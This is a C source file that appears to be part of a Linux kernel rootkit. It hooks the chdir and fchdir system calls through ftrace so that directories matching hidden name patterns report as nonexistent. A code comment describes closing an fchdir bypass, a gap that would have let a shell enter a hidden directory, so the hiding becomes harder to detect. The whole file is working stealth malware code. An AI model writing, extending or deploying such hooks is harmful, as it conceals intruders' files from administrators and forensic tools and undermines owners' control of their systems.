#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_stat.h"
#include "../include/nch_str.h"
#include "../include/hiding_directory_def.h"

static asmlinkage long (*orig_chdir)(const struct pt_regs *);
static asmlinkage long (*orig_chdir32)(const struct pt_regs *);
static asmlinkage long (*orig_fchdir)(const struct pt_regs *);
static asmlinkage long (*orig_fchdir32)(const struct pt_regs *);

static notrace asmlinkage long hook_chdir(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_chdir(regs);
}

static notrace asmlinkage long hook_chdir32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_chdir32(regs);
}

/* v6.15 (critic finding): fchdir was not hooked, so a shell already
 * holding an fd to a hidden directory could still enter it. We cannot
 * re-check the path from an fd cheaply without path resolution, but we
 * CAN deny when the dentry name matches a hidden pattern — the same
 * cheap name test the getdents/stat layers use. */
static notrace asmlinkage long hook_fchdir(const struct pt_regs *regs) {
    int fd = (int)regs->di;
    struct fd f;
    struct file *fp;
    int i;

    f = fdget(fd);
    fp = NCH_FD_FILE(f);
    if (!fp) {
        fdput(f);
        return orig_fchdir(regs);
    }
    if (fp->f_path.dentry && fp->f_path.dentry->d_name.name) {
        const char *name = fp->f_path.dentry->d_name.name;
        for (i = 0; nch_patterns[i]; i++) {
            if (ci_contains(name, nch_patterns[i])) {
                fdput(f);
                return -ENOENT;
            }
        }
    }
    fdput(f);
    return orig_fchdir(regs);
}

static notrace asmlinkage long hook_fchdir32(const struct pt_regs *regs) {
    int fd = (int)regs->bx;
    struct fd f;
    struct file *fp;
    int i;

    f = fdget(fd);
    fp = NCH_FD_FILE(f);
    if (!fp) {
        fdput(f);
        return orig_fchdir32(regs);
    }
    if (fp->f_path.dentry && fp->f_path.dentry->d_name.name) {
        const char *name = fp->f_path.dentry->d_name.name;
        for (i = 0; nch_patterns[i]; i++) {
            if (ci_contains(name, nch_patterns[i])) {
                fdput(f);
                return -ENOENT;
            }
        }
    }
    fdput(f);
    return orig_fchdir32(regs);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_chdir", hook_chdir, &orig_chdir),
    HOOK("__ia32_sys_chdir", hook_chdir32, &orig_chdir32),
    HOOK("__x64_sys_fchdir", hook_fchdir, &orig_fchdir),
    HOOK("__ia32_sys_fchdir", hook_fchdir32, &orig_fchdir32),
};
#else
/* <4.17: bodies are ftrace-style — registered but inert would crash
 * (NULL RIP, serial-verified). Gated empty until per-hook conversion
 * (P6). See docs/KPROBE_BACKEND.md. */
static struct ftrace_hook hooks[0];
#endif

notrace int hiding_chdir_init(void) {
    return fh_install_hooks(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_chdir_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
